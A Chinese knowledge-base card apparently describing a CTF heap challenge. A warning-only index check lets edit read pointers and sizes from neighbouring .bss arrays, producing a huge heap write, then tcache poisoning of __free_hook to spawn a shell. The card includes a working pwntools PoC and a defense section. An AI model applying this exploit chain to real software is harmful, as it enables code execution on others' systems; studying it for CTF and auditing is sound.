---
id: binary-pwn-heap-menu-type-index-check-no-exit-cross-array-oob
title: 菜单类型/下标校验只提示不退出：跨类型数组越界把相邻 chunklist/sizelist 当本类型指针与大小，造超大 heap 写后 tcache 毒化
type: scenario
domain: binary
path: binary/pwn/heap
technique: menu-index-check-no-exit-cross-array-oob-heap-overwrite
tags:
- pwn
- heap
- oob
- chunklist
- sizelist
- bss
- tcache-poison
- free-hook
- glibc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1102
  verified_at: '2026-12-13T01:46:08+08:00'
  notes: 已对照原文sh题与图10-12核对：chunklist3位于bss低地址、chunklist3[5]命中chunklist1[1]合法堆指针、sizelist3[5]取chunklist3[0]高32位得0x5555大size（图8 gdb显示nbytes=0x5555）、校验只puts不exit，堆机制与exp一致；已补充edit逐字节随机异或需先借lucky把rand1/rand2置0的前置步骤并将该步加入PoC；末次free先触发__free_hook再校验size的细节成立；正文中含赛题命名空间前缀的既有卡ID已改为标题引用。未执行PoC
url: /docs/binary/pwn/heap/binary-pwn-heap-menu-type-index-check-no-exit-cross-array-oob/
draft: false
kb_aliases:
- 检查不 exit 堆越界
- chunklist 跨类型越界
- sizelist 大 size 堆溢出
- 类型索引未校验堆题
- cross-array chunklist OOB
---

## 一句话结论

多类型菜单的 groom/edit 对 `idx > 2` 只 `puts` 一句提示、没有 return/exit，且各类型的 `chunklistN`/`sizelistN` 在 `.bss` 中相邻排列；选择超出范围的类型与下标时，本类型读到的“chunk 指针”和“size”会分别落到相邻数组的堆指针与其高 32 位（一个很大的数），于是 `read` 以巨大长度写入一个受控堆块，形成覆盖多个块的大窗口；配合 chunk size 合并即可把 tcache fd 投毒到 `__free_hook`。

## 原理

- 代码形如：
  - `v5 = getnum(); if (v5 > 2) puts("Do you really want to groom the sheep?");`
  - `if (!chunklist1[v5] || !sizelist1[v5]) puts("But there is no sheep, isn't it?");`
  - `read(0, (void *)chunklist1[v5], (int)sizelist1[v5]);`
  - `for (j = 0; j < sizelist1[v5]; ++j) *((_BYTE *)chunklist1[v5] + j) ^= getrandnum();`（edit 还会逐字节异或伪随机数，需先借 lucky 功能把 rand1/rand2 置 0）
  两处校验都只打印警告，没有 `continue`/`return`/`exit`，越界访问照常执行。
- `.bss` 布局（文章示例）：`chunklist3` 在 0x3080，低于 `chunklist1` 0x30A0、`chunklist2` 0x30C0；`sizelist3` 0x3070、`sizelist2` 0x30D8、`sizelist1` 0x30E8、`rand1` 0x30F8 依次相邻。索引是 `unsigned int`，只能向高地址越界。
- 跨类型取值：选 type 3、idx 5 时，`chunklist3[5]` 落在 `chunklist1[1]`（一个合法堆指针），`sizelist3[5]` 落在 `chunklist3[0]` 的高 32 位（堆地址 0x5555… 的高位，约 0x5555），于是 `read` 向该堆指针写入最多约 0x5555 字节，足以覆盖其后的多个 chunk。
- 利用：先用 show/unsorted bin 泄露 libc；用这个超大写把下一批块的 size 改成 0x91，制造 chunk 合并/重叠；再按 0x30 尺寸重新布置，释放出两个块构造 tcache 链，用重叠块 edit 把 fd 改为 `__free_hook`，两次申请后写入 `/bin/sh` 与 `system`，free 触发 getshell。
- 边界：成立依赖“错误校验不中断 + 数组相邻布局导致跨类型取值”，以及 tcache/`__free_hook` 可用（文章示例为 glibc 2.31 一类；2.35 需改走 IO/其他目标，但文章指出已有任意申请 + edit 后布置 IO 并不难）。原文远程未提供 libc，作者用本地 2.31 打通。

## 触发条件

- 多类型菜单堆题：每类型有独立的 `chunklistN` 与 `sizelistN` 全局数组，且 edit 使用数组中的指针与 size；
- 类型/下标校验只打印提示、不终止流程；下标为无符号，越界只能向高地址；
- edit 写入内容可控制（若存在随机异或等编码，需能预测或置零随机源，见利用步骤 2）；
- 目标数组在 `.bss` 中排列使得越界项能命中另一个数组的指针/大整数（或 `rand` 等高熵值）；
- 有 libc 泄露能力，且 glibc 的 `__free_hook`/tcache 可打。

## 利用步骤

1. 申请多个 0x30/0xa0 块，释放一部分制造 unsorted bin，用 show 泄露 `main_arena` 得到 libc base。
2. 先用本地同版本 libc 复现 rand1/rand2/rand3 并算出校验值 `rand3=(rand2+rand1*rand3)&0xff`，借 lucky 功能把 rand1/rand2 置 0（关闭 edit 的随机异或）；再用 edit(type=3, idx=5) 触发跨类型越界：写入 `'a'*0x20 + p64(0) + p64(0x91)`，把相邻块 size 改成 0x91，构造可合并/重叠的块。
3. 释放相关块并用一个 0x80 申请切割出重叠区域，按 0x30 尺寸重新申请，形成 tcache 链。
4. 用重叠块的 edit 写入 `'a'*0x20 + p64(0) + p64(31) + p64(free_hook)`，覆盖空闲块 fd 为 `__free_hook`。
5. 连续两次 add 取回块，第二次写 `system`；另一块写 `/bin/sh` 后 delete，触发 `system('/bin/sh')`。

## PoC

```python
from ctypes import CDLL
# 文章 sh 题关键片段（菜单封装略）
for i in range(3): delete(1, i)
for i in range(3): delete(2, i)
delete(3, 0)
delete(4, 0)                     # 制造 unsorted bin
for i in range(3): add(1, 0xa0)
for i in range(3): add(2, 0xa0)
add(3, 0xa0)
add(4, 0x60)                     # 切割 unsorted bin
show(4, 0)
libcbase = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - 0x1ecc80

# 借 lucky 把 rand1/rand2 置 0，关闭 edit 的逐字节随机异或（rand3 用本地同版本 libc 复现）
LIBC = CDLL('libc.so.6'); r1, r2, r3 = LIBC.rand(), LIBC.rand(), LIBC.rand()
p.sendlineafter(menu, str(5)); p.sendlineafter("Let me check.", str((r2 + r1 * r3) & 0xff))
p.sendafter("number1:", p64(0)); p.sendafter("number2:", p64(0))

# 跨类型越界：type 3 idx 5 的 size 取到堆指针高 32 位（约 0x5555）
edit(3, 5, b'a'*0x20 + p64(0) + p64(0x91))
delete(1, 2)
add(4, 0x80)
delete(2, 1); delete(2, 0)
edit(4, 0, b'a'*0x20 + p64(0) + p64(31) + p64(libcbase + libc.sym['__free_hook']))
add(2, 0x20); add(2, 0x20)
edit(2, 0, b'/bin/sh\x00')
edit(2, 1, p64(libcbase + libc.sym['system']))
delete(2, 0)                     # free('/bin/sh') -> system
```

说明：`0x1ecc80` 为文章本地 libc 的泄露偏移；远程未给 libc 时需按目标版本调整或改用其他泄露/IO 链。节选省略了初始 0xa0/0x60 布局申请；lucky 步为必需——它把 rand1/rand2 置 0，使 edit 的逐字节随机异或成为空操作，否则越界的 payload 会被随机数破坏。

## 变体与关联

- 关联：既有卡 `binary-pwn-heap-unbounded-idx-pointer-array-mmap-fixed-offset-arbitrary-write`（idx 完全无上限、单数组）与「负下标全局指针数组越界：改 stdout 泄 libc + 经 __dso_handle 两跳改写 __free_hook 为 system」（只查上界不查下界、负下标）都是“索引校验缺失 + 全局数组当指针表”；本卡的差异是**多类型数组相邻 + 校验只提示不退出**，用一类型的数组项去读另一类型的指针与大小，先获得超大 heap 写再走常规 tcache 链。
- 变体：把越界项落到 `sizelist`/`rand`/指针高 32 位都能得到大 size；若数组顺序相反则用负下标向低地址越界。
- 变体：若溢出只能改 size 字段，可接 off-by-null/House of Einherjar、unsorted bin 重叠等（见既有 heap 卡）。

## 检测与防御

- 审计：所有 `if (idx > N)`/NULL 检查后是否真正中断；多类型数组是否共享下标空间；`read/edit` 的 size 与指针是否来自同一类型数组；`.bss` 中数组相邻布局是否可被越界项利用。
- 代码修复：校验失败必须 `return/continue/exit`；下标同时检查上下界并限制类型枚举；把指针与 size 封装为结构体数组，避免跨数组错位。
- 防护：PIE/ASLR 只增加地址难度；关键是将 `__free_hook` 等移除（glibc 2.34+）并启用 tcache safe-linking，同时保持严格边界检查。
- 利用侧注意：unsigned 下标只能向上越界，先确认目标数组高地址侧是否有可用的大整数 size；否则优先找负下标/有符号漏洞。
